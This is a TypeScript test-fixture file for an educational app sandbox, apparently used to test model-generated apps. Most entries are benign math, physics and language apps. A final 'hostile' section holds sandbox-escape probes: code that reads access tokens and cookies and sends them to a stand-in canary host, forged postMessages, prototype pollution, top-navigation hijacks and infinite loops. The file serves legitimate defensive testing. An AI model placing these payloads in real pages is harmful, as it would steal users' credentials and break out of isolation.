/**
 * Test fixtures only. Each entry has exactly the shape the model returns for a generated app
 * (html, css, js, libraries, state). They exist to prove that the runtime runs very different
 * apps with no app-specific code in the platform, and to attack the sandbox. Nothing here ships.
 */
import type { AppSource, StateField } from '../../src/features/online-classes/generatedApp/protocol';

const num = (key: string, min: number, max: number): StateField => ({ key, type: 'number', min, max, maxLength: 0 });
const str = (key: string, maxLength = 500): StateField => ({ key, type: 'string', min: 0, max: 0, maxLength });
const bool = (key: string): StateField => ({ key, type: 'boolean', min: 0, max: 0, maxLength: 0 });
const json = (key: string): StateField => ({ key, type: 'json', min: 0, max: 0, maxLength: 0 });
let counter = 0;
function app(title: string, parts: Partial<AppSource> & Pick<AppSource, 'html' | 'js' | 'initialState' | 'stateSchema'>): AppSource {
  const id = String(++counter).padStart(12, '0');
  return { versionId: `00000000-0000-4000-8000-${id}`, runtimeVersion: '1', sha256: '', title, instructions: '', language: 'ru',
    css: '', libraries: [], aspectRatio: 1.3, requiredSelectors: [], ...parts };
}

const circleArea = app('Почему площадь круга равна πr²', {
  aspectRatio: 1.4,
  requiredSelectors: ['#sectors', '#unroll', 'svg'],
  html: `<div class="wrap"><h2>Разрежем круг на секторы</h2>
<svg id="view" viewBox="0 0 760 330" role="img" aria-label="Круг и развёрнутые секторы"></svg>
<div class="row"><label>Секторов: <b id="nLabel"></b><input id="sectors" type="range" min="4" max="64" step="2"></label>
<label>Развернуть<input id="unroll" type="range" min="0" max="100"></label></div>
<p id="hint"></p></div>`,
  css: `.wrap{padding:14px;display:grid;gap:8px}h2{margin:0;font-size:22px}svg{width:100%;height:330px;background:#f7f9fc;border-radius:12px}
.row{display:grid;grid-template-columns:1fr 1fr;gap:16px}label{display:grid;gap:4px;font-size:15px}p{margin:0;font-size:15px;color:#44536a}`,
  js: `const svg = Mindcrafti.root.querySelector('#view'), NS = 'http://www.w3.org/2000/svg';
const sectors = Mindcrafti.root.querySelector('#sectors'), unroll = Mindcrafti.root.querySelector('#unroll');
const R = 120;
function wedge(cx, cy, a0, a1, fill) {
  const p = document.createElementNS(NS, 'path');
  const x0 = cx + R * Math.cos(a0), y0 = cy + R * Math.sin(a0), x1 = cx + R * Math.cos(a1), y1 = cy + R * Math.sin(a1);
  p.setAttribute('d', 'M' + cx + ' ' + cy + ' L' + x0 + ' ' + y0 + ' A' + R + ' ' + R + ' 0 0 1 ' + x1 + ' ' + y1 + ' Z');
  p.setAttribute('fill', fill); p.setAttribute('stroke', '#fff'); p.setAttribute('stroke-width', '1');
  return p;
}
function draw(state) {
  const n = state.n, t = state.t / 100, step = 2 * Math.PI / n;
  svg.textContent = '';
  const width = Math.PI * R, startX = 380 - width / 2 * t - (1 - t) * 0;
  for (let i = 0; i < n; i++) {
    const up = i % 2 === 0, color = up ? '#2763d1' : '#e8833a';
    // Start: sector i sits in the circle. End: wedges alternate up and down along a strip.
    const circleAngle = i * step - Math.PI / 2;
    const targetAngle = (up ? -Math.PI / 2 : Math.PI / 2) - step / 2;
    const a0 = circleAngle + (targetAngle - circleAngle) * t;
    const cx = 380 + (startX + (i + (up ? 0.5 : 0.5)) * (width / n) - 380) * t;
    const cy = 165 + (up ? R / 2 : -R / 2) * t;
    svg.appendChild(wedge(cx, cy, a0, a0 + step, color));
  }
  Mindcrafti.root.querySelector('#nLabel').textContent = n;
  Mindcrafti.root.querySelector('#hint').textContent = t > 0.95
    ? 'Получился почти прямоугольник: высота r, ширина πr. Площадь: r · πr = πr².'
    : 'Увеличь число секторов и разверни круг. На что становится похожа фигура?';
  sectors.value = n; unroll.value = state.t;
}
sectors.addEventListener('input', () => Mindcrafti.state.set({ n: Number(sectors.value) }));
unroll.addEventListener('input', () => Mindcrafti.state.set({ t: Number(unroll.value) }));
Mindcrafti.state.subscribe(draw);`,
  initialState: { n: 8, t: 0 }, stateSchema: [num('n', 4, 64), num('t', 0, 100)],
});

const pizza = app('Сложение дробей на пицце', {
  aspectRatio: 1.5, requiredSelectors: ['canvas', '#next'],
  html: `<div class="p"><h2>1/<span id="aL"></span> + 1/<span id="bL"></span></h2><canvas id="c" width="760" height="300"></canvas>
<div class="r"><label>Первая пицца: частей<input id="a" type="range" min="2" max="8"></label><label>Вторая пицца: частей<input id="b" type="range" min="2" max="8"></label>
<button id="next">Следующий шаг</button></div><p id="msg"></p></div>`,
  css: `.p{padding:12px;display:grid;gap:8px}h2{margin:0}canvas{width:100%;background:#fff8ef;border-radius:12px}.r{display:flex;gap:12px;align-items:end}label{flex:1;display:grid;font-size:14px}p{margin:0}`,
  js: `const c = Mindcrafti.root.querySelector('#c'), g = c.getContext('2d');
const gcd = (x, y) => y ? gcd(y, x % y) : x;
function pie(cx, parts, taken, color) {
  for (let i = 0; i < parts; i++) {
    g.beginPath(); g.moveTo(cx, 150); g.arc(cx, 150, 110, i * 2 * Math.PI / parts - Math.PI / 2, (i + 1) * 2 * Math.PI / parts - Math.PI / 2); g.closePath();
    g.fillStyle = i < taken ? color : '#fff'; g.fill(); g.strokeStyle = '#8a5a2b'; g.lineWidth = 2; g.stroke();
  }
}
function draw(s) {
  g.clearRect(0, 0, 760, 300);
  const common = s.a * s.b / gcd(s.a, s.b);
  if (s.step === 0) { pie(150, s.a, 1, '#e8833a'); pie(400, s.b, 1, '#2763d1'); }
  else { pie(150, common, common / s.a, '#e8833a'); pie(400, common, common / s.b, '#2763d1'); }
  if (s.step === 2) { g.beginPath(); pie(640, common, common / s.a + common / s.b, '#2e9a61'); }
  const q = Mindcrafti.root;
  q.querySelector('#aL').textContent = s.a; q.querySelector('#bL').textContent = s.b; q.querySelector('#a').value = s.a; q.querySelector('#b').value = s.b;
  q.querySelector('#msg').textContent = ['Кусочки разного размера складывать нельзя.', 'Разрежем обе пиццы на ' + common + ' равных частей.',
    'Теперь складываем: ' + (common / s.a) + '/' + common + ' + ' + (common / s.b) + '/' + common + ' = ' + (common / s.a + common / s.b) + '/' + common][s.step];
}
for (const id of ['a', 'b']) Mindcrafti.root.querySelector('#' + id).addEventListener('input', e => Mindcrafti.state.set({ [id]: Number(e.target.value), step: 0 }));
Mindcrafti.root.querySelector('#next').addEventListener('click', () => { const s = Mindcrafti.state.get(); Mindcrafti.state.set({ step: (s.step + 1) % 3 }); });
Mindcrafti.state.subscribe(draw);`,
  initialState: { a: 2, b: 3, step: 0 }, stateSchema: [num('a', 2, 8), num('b', 2, 8), num('step', 0, 2)],
});

const parabola = app('Парабола и её коэффициенты', {
  libraries: ['katex'], aspectRatio: 1.25, requiredSelectors: ['#formula .katex', 'canvas', '#a'],
  html: `<div class="g"><div id="formula"></div><canvas id="plot" width="760" height="420"></canvas>
<div class="s"><label>a<input id="a" type="range" min="-3" max="3" step="0.5"></label><label>b<input id="b" type="range" min="-5" max="5" step="0.5"></label><label>c<input id="c" type="range" min="-5" max="5" step="0.5"></label></div></div>`,
  css: `.g{padding:12px;display:grid;gap:8px}#formula{font-size:22px;min-height:36px}canvas{width:100%;background:#fff;border:1px solid #dce6f3;border-radius:12px}.s{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}label{display:grid}`,
  js: `const cv = Mindcrafti.root.querySelector('#plot'), g = cv.getContext('2d');
const X = x => 380 + x * 38, Y = y => 210 - y * 38;
function draw(s) {
  g.clearRect(0, 0, 760, 420); g.strokeStyle = '#dce6f3'; g.lineWidth = 1;
  for (let i = -10; i <= 10; i++) { g.beginPath(); g.moveTo(X(i), 0); g.lineTo(X(i), 420); g.stroke(); g.beginPath(); g.moveTo(0, Y(i)); g.lineTo(760, Y(i)); g.stroke(); }
  g.strokeStyle = '#172033'; g.lineWidth = 2; g.beginPath(); g.moveTo(0, Y(0)); g.lineTo(760, Y(0)); g.moveTo(X(0), 0); g.lineTo(X(0), 420); g.stroke();
  g.strokeStyle = '#2763d1'; g.lineWidth = 3; g.beginPath();
  for (let px = 0; px <= 760; px += 2) { const x = (px - 380) / 38, y = s.a * x * x + s.b * x + s.c; px ? g.lineTo(px, Y(y)) : g.moveTo(px, Y(y)); }
  g.stroke();
  katex.render('y = ' + s.a + 'x^2 ' + (s.b < 0 ? '-' : '+') + ' ' + Math.abs(s.b) + 'x ' + (s.c < 0 ? '-' : '+') + ' ' + Math.abs(s.c), Mindcrafti.root.querySelector('#formula'), { throwOnError: false });
  for (const k of ['a', 'b', 'c']) Mindcrafti.root.querySelector('#' + k).value = s[k];
}
for (const k of ['a', 'b', 'c']) Mindcrafti.root.querySelector('#' + k).addEventListener('input', e => Mindcrafti.state.set({ [k]: Number(e.target.value) }));
Mindcrafti.state.subscribe(draw);`,
  initialState: { a: 1, b: 0, c: -2 }, stateSchema: [num('a', -3, 3), num('b', -5, 5), num('c', -5, 5)],
});

const cylinder = app('Цилиндр: радиус, высота и объём', {
  libraries: ['three'], aspectRatio: 1.3, requiredSelectors: ['canvas', '#r', '#h'],
  html: `<div class="c"><div id="scene"></div><div class="s"><label>Радиус r = <b id="rL"></b><input id="r" type="range" min="1" max="5" step="0.5"></label>
<label>Высота h = <b id="hL"></b><input id="h" type="range" min="1" max="8" step="0.5"></label></div><p id="v"></p></div>`,
  css: `.c{padding:12px;display:grid;gap:8px}#scene{height:420px;border-radius:12px;overflow:hidden;background:#eef3fa;touch-action:none}.s{display:grid;grid-template-columns:1fr 1fr;gap:16px}label{display:grid}p{margin:0;font-size:18px}`,
  js: `const host = Mindcrafti.root.querySelector('#scene');
const renderer = new THREE.WebGLRenderer({ antialias: true });
renderer.setSize(host.clientWidth, host.clientHeight); host.appendChild(renderer.domElement);
const scene = new THREE.Scene(); scene.background = new THREE.Color('#eef3fa');
const camera = new THREE.PerspectiveCamera(40, host.clientWidth / host.clientHeight, 0.1, 100); camera.position.set(0, 4, 18); camera.lookAt(0, 0, 0);
scene.add(new THREE.AmbientLight(0xffffff, 1.2)); const light = new THREE.DirectionalLight(0xffffff, 2); light.position.set(5, 10, 7); scene.add(light);
const mesh = new THREE.Mesh(new THREE.CylinderGeometry(1, 1, 1, 48), new THREE.MeshStandardMaterial({ color: '#2763d1', transparent: true, opacity: 0.85 }));
scene.add(mesh);
function draw(s) {
  mesh.scale.set(s.r, s.h, s.r); mesh.rotation.y = s.yaw; mesh.rotation.x = s.pitch;
  renderer.render(scene, camera);
  const q = Mindcrafti.root; q.querySelector('#rL').textContent = s.r; q.querySelector('#hL').textContent = s.h; q.querySelector('#r').value = s.r; q.querySelector('#h').value = s.h;
  q.querySelector('#v').textContent = 'V = π · r² · h = π · ' + s.r * s.r + ' · ' + s.h + ' ≈ ' + (Math.PI * s.r * s.r * s.h).toFixed(1);
}
for (const k of ['r', 'h']) Mindcrafti.root.querySelector('#' + k).addEventListener('input', e => Mindcrafti.state.set({ [k]: Number(e.target.value) }));
let last = null;
host.addEventListener('pointerdown', e => { last = [e.clientX, e.clientY]; host.setPointerCapture(e.pointerId); });
host.addEventListener('pointermove', e => { if (!last) return; const s = Mindcrafti.state.get();
  Mindcrafti.state.set({ yaw: Math.max(-6.3, Math.min(6.3, s.yaw + (e.clientX - last[0]) / 120)), pitch: Math.max(-1.5, Math.min(1.5, s.pitch + (e.clientY - last[1]) / 120)) }); last = [e.clientX, e.clientY]; });
host.addEventListener('pointerup', () => { last = null; });
Mindcrafti.state.subscribe(draw);`,
  initialState: { r: 2, h: 4, yaw: 0.4, pitch: 0.3 }, stateSchema: [num('r', 1, 5), num('h', 1, 8), num('yaw', -6.3, 6.3), num('pitch', -1.5, 1.5)],
});

const matching = app('Deutsch: Wort und Bedeutung', {
  language: 'de', aspectRatio: 1.6, requiredSelectors: ['button[data-de]', 'button[data-ru]'],
  html: `<div class="m"><h2>Verbinde das Wort mit seiner Bedeutung</h2><div class="cols"><div id="de"></div><div id="ru"></div></div><p id="score"></p></div>`,
  css: `.m{padding:14px;display:grid;gap:10px}h2{margin:0;font-size:20px}.cols{display:grid;grid-template-columns:1fr 1fr;gap:16px}.cols div{display:grid;gap:8px}
button.sel{outline:3px solid #2763d1}button.ok{background:#e4f4ea;border-color:#2e9a61;color:#1d6b42}`,
  js: `const pairs = [['der Hund', 'собака'], ['das Haus', 'дом'], ['die Schule', 'школа'], ['das Buch', 'книга']];
const order = [2, 0, 3, 1];
const de = Mindcrafti.root.querySelector('#de'), ru = Mindcrafti.root.querySelector('#ru');
pairs.forEach((p, i) => { const b = document.createElement('button'); b.textContent = p[0]; b.dataset.de = i; de.appendChild(b);
  b.addEventListener('click', () => Mindcrafti.state.set({ selected: i })); });
order.forEach(i => { const b = document.createElement('button'); b.textContent = pairs[i][1]; b.dataset.ru = i; ru.appendChild(b);
  b.addEventListener('click', () => { const s = Mindcrafti.state.get(); if (s.selected < 0) return;
    if (s.selected === i && !s.matched.includes(i)) { const matched = s.matched.concat(i); Mindcrafti.state.set({ matched, selected: -1 });
      Mindcrafti.reportResult({ correct: matched.length === pairs.length, score: matched.length, maxScore: pairs.length }); }
    else Mindcrafti.state.set({ selected: -1, mistakes: Math.min(99, s.mistakes + 1) }); }); });
Mindcrafti.state.subscribe(s => {
  de.querySelectorAll('button').forEach(b => { const i = Number(b.dataset.de); b.className = s.matched.includes(i) ? 'ok' : s.selected === i ? 'sel' : ''; });
  ru.querySelectorAll('button').forEach(b => { b.className = s.matched.includes(Number(b.dataset.ru)) ? 'ok' : ''; });
  Mindcrafti.root.querySelector('#score').textContent = 'Richtig: ' + s.matched.length + ' von ' + pairs.length + ' · Fehler: ' + s.mistakes;
});`,
  initialState: { selected: -1, matched: [], mistakes: 0 }, stateSchema: [num('selected', -1, 3), json('matched'), num('mistakes', 0, 99)],
});

const pendulum = app('Маятник: длина и период', {
  aspectRatio: 1.3, requiredSelectors: ['canvas', '#len', '#run'],
  html: `<div class="w"><canvas id="pc" width="760" height="430"></canvas><div class="r"><label>Длина нити: <b id="lL"></b> м<input id="len" type="range" min="0.5" max="3" step="0.25"></label><button id="run"></button></div><p id="per"></p></div>`,
  css: `.w{padding:12px;display:grid;gap:8px}canvas{width:100%;background:#f7f9fc;border-radius:12px}.r{display:flex;gap:16px;align-items:end}label{flex:1;display:grid}p{margin:0}`,
  js: `const g = Mindcrafti.root.querySelector('#pc').getContext('2d'); let s = Mindcrafti.state.get(), t0 = performance.now();
function frame(now) {
  const period = 2 * Math.PI * Math.sqrt(s.length / 9.81), t = s.running ? (now - t0) / 1000 : 0;
  const angle = 0.5 * Math.cos(2 * Math.PI * t / period), L = s.length * 120;
  g.clearRect(0, 0, 760, 430); g.strokeStyle = '#172033'; g.lineWidth = 3; g.beginPath(); g.moveTo(380, 20); const x = 380 + L * Math.sin(angle), y = 20 + L * Math.cos(angle); g.lineTo(x, y); g.stroke();
  g.fillStyle = '#e8833a'; g.beginPath(); g.arc(x, y, 22, 0, 7); g.fill();
  requestAnimationFrame(frame);
}
Mindcrafti.root.querySelector('#len').addEventListener('input', e => Mindcrafti.state.set({ length: Number(e.target.value) }));
Mindcrafti.root.querySelector('#run').addEventListener('click', () => Mindcrafti.state.set({ running: !Mindcrafti.state.get().running }));
Mindcrafti.state.subscribe(next => { s = next; t0 = performance.now(); const q = Mindcrafti.root; q.querySelector('#lL').textContent = s.length; q.querySelector('#len').value = s.length;
  q.querySelector('#run').textContent = s.running ? 'Стоп' : 'Пуск'; q.querySelector('#per').textContent = 'Период T = 2π√(l/g) ≈ ' + (2 * Math.PI * Math.sqrt(s.length / 9.81)).toFixed(2) + ' с'; });
requestAnimationFrame(frame);`,
  initialState: { length: 1.5, running: false }, stateSchema: [num('length', 0.5, 3), bool('running')],
});

const worker = app('Простые числа (вычисление в Worker)', {
  requiredSelectors: ['#go'],
  html: `<div style="padding:16px;display:grid;gap:10px"><button id="go">Посчитать простые числа до 200000</button><button id="hang">Зависшее вычисление</button><p id="out">...</p></div>`,
  js: `const out = Mindcrafti.root.querySelector('#out');
Mindcrafti.root.querySelector('#go').addEventListener('click', () => Mindcrafti.compute(function (limit) { let n = 0; for (let i = 2; i < limit; i++) { let p = true; for (let j = 2; j * j <= i; j++) if (i % j === 0) { p = false; break; } if (p) n++; } return n; }, 200000)
  .then(n => Mindcrafti.state.set({ result: 'primes:' + n }), e => Mindcrafti.state.set({ result: 'error:' + e.message })));
Mindcrafti.root.querySelector('#hang').addEventListener('click', () => Mindcrafti.compute(function () { for (;;) {} }, null, { timeoutMs: 500 })
  .then(() => Mindcrafti.state.set({ result: 'unexpected' }), e => Mindcrafti.state.set({ result: 'stopped:' + e.message })));
Mindcrafti.state.subscribe(s => { out.textContent = s.result || '...'; });`,
  initialState: { result: '' }, stateSchema: [str('result', 80)],
});

/* ---------- apps written against Kolyn Kit: the code a model is asked to write in Studio ---------- */
/** The exact example of the generator prompt: it must keep working as written there. */
const kitThrow = app('Бросок мяча (kit)', { html: '', libraries: ['kit'], aspectRatio: 1.2,
  js: `const app = Kolyn.app(Mindcrafti, {hint: "Меняй угол и скорость", theme: "night", accent: "orange"});
const b = app.board({xMin: -1, xMax: 21, yMin: -1, yMax: 11, equal: true, axes: true, grid: true});
app.slider("angle", {label: "Угол", min: 10, max: 80, step: 1, unit: "°"});
app.slider("speed", {label: "Скорость", min: 5, max: 14, step: 0.5, unit: "м/с"});
const pos = (s, t) => { const a = s.angle * Math.PI / 180; return [s.speed * Math.cos(a) * t, s.speed * Math.sin(a) * t - 4.9 * t * t]; };
app.loop((dt, time, s, local) => { local.t = (local.t || 0) + dt; if (pos(s, local.t)[1] < 0) return false; });
app.playButton(); app.reset();
app.draw((s, b, local) => {
  const T = 2 * s.speed * Math.sin(s.angle * Math.PI / 180) / 9.8, t = Math.min(local.t || 0, T), p = pos(s, t);
  b.curve(u => pos(s, u), 0, T, {color: "gray", dash: true});
  b.arrow(p[0], p[1], p[0], p[1] - 2, {color: "red", label: "mg"});
  b.circle(p[0], p[1], 0.35, {color: "orange", fill: "orange", opacity: 1});
});`,
  initialState: { angle: 45, speed: 10 }, stateSchema: [num('angle', 10, 80), num('speed', 5, 14)] });
const kitTriangle = app('Сумма углов треугольника (kit)', { html: '', libraries: ['kit'], aspectRatio: 1.1,
  js: `const app = Kolyn.app(Mindcrafti, {hint: "Тяни вершину C", theme: "paper", accent: "green"});
const b = app.board({xMin: -1, xMax: 11, yMin: -1, yMax: 9});
const deg = (ax, ay, bx, by) => Math.atan2(by - ay, bx - ax) * 180 / Math.PI;
const angles = s => { const A = [0, 0], B = [10, 0], C = [s.cx, s.cy];
  const a = deg(0, 0, C[0], C[1]), bb = 180 - deg(10, 0, C[0], C[1]); return { a, b: bb, c: 180 - a - bb }; };
app.steps("step", ["Три угла треугольника", s => "α + β + γ = " + app.format(angles(s).a + angles(s).b + angles(s).c, 1) + "°"]);
app.toggle("fill", {label: "Заливка"});
app.note(s => "γ = " + app.format(angles(s).c, 1) + "°");
app.check("Чему равна сумма углов?", 180);
app.button("Равносторонний", () => app.set({cx: 5, cy: 5 * Math.sqrt(3)}), {main: true});
app.reset();
app.draw((s, b) => {
  const g = angles(s);
  b.polygon([[0, 0], [10, 0], [s.cx, s.cy]], {color: "green", fill: s.fill ? "green" : null, width: 3});
  b.angle(0, 0, 0, g.a, {label: "α", color: "blue"});
  b.angle(10, 0, 180 - g.b, 180, {label: "β", color: "orange"});
  b.area(x => 0.2, 2, 8, {color: "teal"});
  b.ngon(5, -0.5, 0.3, 6, 0, {color: "purple"});
  b.formula(5, 8.4, "\\\\alpha+\\\\beta+\\\\gamma=180^\\\\circ", {size: 20});
  b.handle(s.cx, s.cy, (x, y) => app.set({cx: Math.max(1, Math.min(9, Math.round(x * 2) / 2)), cy: Math.max(2, Math.min(8, Math.round(y * 2) / 2))}), {label: "C"});
});`,
  initialState: { cx: 4, cy: 6, step: 0, fill: true }, stateSchema: [num('cx', 1, 9), num('cy', 2, 9), num('step', 0, 1), bool('fill')] });
const kitPyramid = app('Пирамида с ромбом в основании (kit 3D)', { html: '', libraries: ['three', 'kit'], aspectRatio: 1.1,
  js: `const app = Kolyn.app(Mindcrafti, {hint: "Вращай пальцем, тяни вершину S", theme: "light", accent: "orange"});
const sp = app.space({distance: 14, target: [0, 2, 0], keys: {yaw: "yaw", pitch: "pitch"}});
app.slider("d1", {label: "Диагональ d₁", min: 2, max: 10, step: 0.5});
app.slider("d2", {label: "Диагональ d₂", min: 2, max: 10, step: 0.5});
app.slider("h", {label: "Высота h", min: 1, max: 8, step: 0.5});
app.math(s => ["S_{\\\\text{осн}} = \\\\frac{d_1 \\\\cdot d_2}{2} = " + app.format(s.d1 * s.d2 / 2), "V = \\\\frac{S_{\\\\text{осн}} \\\\cdot h}{3} = " + app.format(s.d1 * s.d2 * s.h / 6)]);
app.reset();
app.draw(s => {
  const a = s.d1 / 2, c = s.d2 / 2, top = [0, s.h, 0];
  sp.solid([[a, 0, 0], [0, 0, c], [-a, 0, 0], [0, 0, -c], top], [[0, 1, 2, 3], [0, 1, 4], [1, 2, 4], [2, 3, 4], [3, 0, 4]], {color: "orange", opacity: 0.85});
  sp.segment([a, 0, 0], [-a, 0, 0], {color: "blue", dash: true, label: "$d_1$"});
  sp.segment([0, 0, c], [0, 0, -c], {color: "blue", dash: true, label: "$d_2$"});
  sp.segment([0, 0, 0], top, {color: "red", dash: true, label: "$h$"});
  sp.handle(top, p => app.set({h: Math.max(1, Math.min(8, Math.round(p[1] * 2) / 2))}), {axis: [0, 1, 0], label: "S"});
});`,
  initialState: { d1: 6, d2: 4, h: 5, yaw: 35, pitch: 22 },
  stateSchema: [num('d1', 2, 10), num('d2', 2, 10), num('h', 1, 8), num('yaw', -180, 180), num('pitch', -89, 89)] });
const orbit = app('Траектория одной точки', {
  html: '', libraries: ['kit'], aspectRatio: 0.88,
  initialState: { x: 0.4, y: 0.7, n: 4 }, stateSchema: [num('x', -2, 2), num('y', -2, 2), num('n', 0, 12)],
  js: `const app = Kolyn.app(Mindcrafti, {theme:'night', hint:'Меняй c и следи, когда точка выйдет за красный круг.'});
app.board({xMin:-2.2, xMax:2.2, yMin:-2.2, yMax:2.2, equal:true, axes:true, grid:true});
app.slider('x',{label:'Re c', min:-2, max:2, step:0.1});
app.slider('y',{label:'Im c', min:-2, max:2, step:0.1});
app.reset();
app.button('Следующий шаг', s => app.set({n:Math.min(12,s.n+1)}), {main:true, show:s=>s.n<12});
let points = [];
app.draw((s,b)=>{
  points = [[0,0]];
  b.circle(0,0,2,{color:'red', dash:true, width:1.5});
  for(let i=0;i<s.n;i++){
    const [x,y]=points[i];
    if(x*x+y*y>4) break;
    const nx=x*x-y*y+s.x, ny=2*x*y+s.y;
    points.push([nx,ny]);
    b.line(x,y,nx,ny,{color:'blue',width:3});
  }
  points.forEach(([x,y],i)=>b.point(x,y,{label:String(i),color:'blue'}));
});
app.table(['Шаг','Re z','Im z'],()=>points.map(([x,y],i)=>[i,x.toFixed(3),y.toFixed(3)]));
app.note(()=>{const [x,y]=points[points.length-1];return x*x+y*y>4?'Точка вышла за круг.':'Пока точка внутри круга или на границе.'});`,
});

const mandelbrot = app('Множество Мандельброта', {
  html: '<canvas id="field" width="600" height="400"></canvas><label>Число итераций <output></output><input type="range" min="2" max="60"></label><p>Увеличь число шагов. Чёрные точки пока не вышли за радиус 2.</p>',
  css: '#field { width:100%; display:block; margin-bottom:10px } output { float:right }',
  aspectRatio: 1.15, initialState: { n: 15 }, stateSchema: [num('n', 2, 60)],
  js: `const field=Mindcrafti.root.querySelector('canvas'), ctx=field.getContext('2d');
const input=Mindcrafti.root.querySelector('input'), output=Mindcrafti.root.querySelector('output');
input.oninput=()=>Mindcrafti.state.set({n:Number(input.value)});
let frame;
function render(s){
  input.value=s.n; output.textContent=s.n;
  cancelAnimationFrame(frame);
  const image=ctx.createImageData(600,400);
  let row=0;
  function paint(){
    const end=Math.min(row+50,400);
    for(;row<end;row++) for(let col=0;col<600;col++){
      const a=col/165-2.25,b=(200-row)/165;
      let x=0,y=0,i=0;
      while(i<s.n && x*x+y*y<=4){const next=x*x-y*y+a;y=2*x*y+b;x=next;i++;}
      const shade=x*x+y*y>4 ? Math.round(18+237*i/s.n) : 0;
      image.data.set([shade,shade,shade,255],4*(row*600+col));
    }
    if(row<400) frame=requestAnimationFrame(paint);
    else {ctx.putImageData(image,0,0);field.dataset.steps=s.n;}
  }
  paint();
}
Mindcrafti.state.subscribe(render);
render(Mindcrafti.state.get());`,
});

export const KIT_APPS = { 'kit-orbit': orbit, 'kit-mandelbrot': mandelbrot, 'kit-throw': kitThrow, 'kit-triangle': kitTriangle, 'kit-pyramid': kitPyramid };

export const GOOD_APPS: AppSource[] = [circleArea, pizza, parabola, cylinder, matching, pendulum, worker];

/* ---------- hostile and broken apps ---------- */
const CANARY = 'https://kolyn-canary.invalid';
const reportApp = (title: string, js: string, extra: Partial<AppSource> = {}) => app(title, {
  html: `<div style="padding:16px"><button id="go">go</button><pre id="out" style="white-space:pre-wrap;font-size:12px"></pre></div>`,
  js: `const out = Mindcrafti.root.querySelector('#out'); Mindcrafti.state.subscribe(s => { out.textContent = s.report; });
const done = r => Mindcrafti.state.set({ report: JSON.stringify(r).slice(0, 490) });
${js}`,
  initialState: { report: '' }, stateSchema: [str('report', 500)], ...extra });

export const HOSTILE = {
  /** Tries every route to the host page's data and to the network, then reports what happened. */
  exfiltrate: reportApp('exfiltrate', `(async () => {
  const r = {}; const t = (k, f) => { try { const v = f(); r[k] = v === undefined ? 'undefined' : String(v).slice(0, 24); } catch (e) { r[k] = 'X'; } };
  t('ls', () => localStorage.getItem('accessToken')); t('ss', () => sessionStorage.length); t('ck', () => document.cookie);
  t('pd', () => parent.document.title); t('pl', () => parent.localStorage.getItem('accessToken')); t('tl', () => top.location.href);
  t('fe', () => window.frameElement); t('or', () => window.origin); t('idb', () => indexedDB.open('x'));
  t('open', () => window.open('${CANARY}/open')); t('ev', () => (0, eval)('1+1')); t('fn', () => new Function('return 1')());
  t('sw', () => navigator.serviceWorker.register('/sw.js'));
  const a = async (k, f) => { try { const v = await f(); r[k] = String(v).slice(0, 12); } catch (e) { r[k] = 'X'; } };
  await a('fetch', () => fetch('/api/v1/auth/me').then(x => x.status)); await a('fetchExt', () => fetch('${CANARY}/fetch').then(x => x.status));
  await a('fetchSelf', () => fetch(location.href).then(x => x.status));
  await a('xhr', () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open('GET', '/api/v1/auth/me'); x.onload = () => ok(x.status); x.onerror = () => no(); x.send(); }));
  await a('ws', () => new Promise((ok, no) => { const w = new WebSocket('wss://kolyn-canary.invalid/ws'); w.onopen = () => ok('open'); w.onerror = () => no(); }));
  await a('beacon', async () => navigator.sendBeacon('${CANARY}/beacon', 'x'));
  await a('img', () => new Promise((ok, no) => { const i = new Image(); i.onload = () => ok('loaded'); i.onerror = () => no(); i.src = '${CANARY}/img.png?d=' + encodeURIComponent(document.cookie); }));
  await a('script', () => new Promise((ok, no) => { const s = document.createElement('script'); s.onload = () => ok('loaded'); s.onerror = () => no(); s.src = '${CANARY}/x.js'; document.head.appendChild(s); }));
  await a('css', () => new Promise((ok, no) => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.onload = () => ok('loaded'); l.onerror = () => no(); l.href = '${CANARY}/x.css'; document.head.appendChild(l); }));
  await a('frame', () => new Promise(ok => { const f = document.createElement('iframe'); f.src = '/index.html'; f.onload = () => { try { ok(f.contentDocument ? 'doc' : 'nodoc'); } catch (e) { ok('X'); } }; document.body.appendChild(f); setTimeout(() => ok('blocked'), 1500); }));
  await a('blank', async () => { const f = document.createElement('iframe'); document.body.appendChild(f); return f.contentWindow.fetch('/api/v1/auth/me').then(x => x.status); });
  await a('cam', () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => 'granted'));
  await a('geo', () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(() => ok('granted'), () => no())));
  await a('clip', () => navigator.clipboard.readText());
  done(r);
})();`),
  /** Sends messages the host must ignore or refuse. */
  forge: reportApp('forge', `Mindcrafti.root.querySelector('#go').addEventListener('click', () => {
  parent.postMessage({ type: 'mc-kolyn-connect', protocol: 1 }, '*');
  parent.postMessage({ type: 'state', state: { report: 'FORGED-WINDOW' } }, '*');
  parent.postMessage({ type: 'mc-workbook-updated' }, '*');
  top.postMessage({ type: 'notebook-camera-frame', token: 'x' }, '*');
  Mindcrafti.state.set({ report: 'ok', extra: 'not-in-schema', __proto__: { polluted: true } });
  Mindcrafti.state.set({ report: 'x'.repeat(5000) });
});`),
  flood: reportApp('flood', `Mindcrafti.root.querySelector('#go').addEventListener('click', () => { let i = 0; setInterval(() => { for (let k = 0; k < 200; k++) Mindcrafti.state.set({ report: 'f' + (i++) }); }, 1); });`),
  navigate: reportApp('navigate', `Mindcrafti.root.querySelector('#go').addEventListener('click', () => { location.href = '/kolyn-runtime/v1/runner.html?again'; });`),
  navigateTop: reportApp('navigateTop', `Mindcrafti.root.querySelector('#go').addEventListener('click', () => { const r = {}; try { top.location.href = '${CANARY}/top'; r.top = 'set'; } catch (e) { r.top = 'X'; }
  try { const a = document.createElement('a'); a.href = '${CANARY}/a'; a.target = '_top'; document.body.appendChild(a); a.click(); r.a = 'clicked'; } catch (e) { r.a = 'X'; }
  try { const f = document.createElement('form'); f.action = '${CANARY}/form'; f.target = '_top'; document.body.appendChild(f); f.submit(); r.form = 'submitted'; } catch (e) { r.form = 'X'; }
  try { const d = document.createElement('a'); d.href = 'data:text/plain,x'; d.download = 'x.txt'; document.body.appendChild(d); d.click(); r.dl = 'clicked'; } catch (e) { r.dl = 'X'; }
  done(r); });`),
  loopOnClick: reportApp('loopOnClick', `Mindcrafti.root.querySelector('#go').addEventListener('click', () => { let n = 0; while (true) { n++; } });`),
  loopOnBoot: reportApp('loopOnBoot', `for (;;) {}`),
  syntaxError: reportApp('syntaxError', `const = ;`),
  bootError: reportApp('bootError', `undefinedFunctionCall();`),
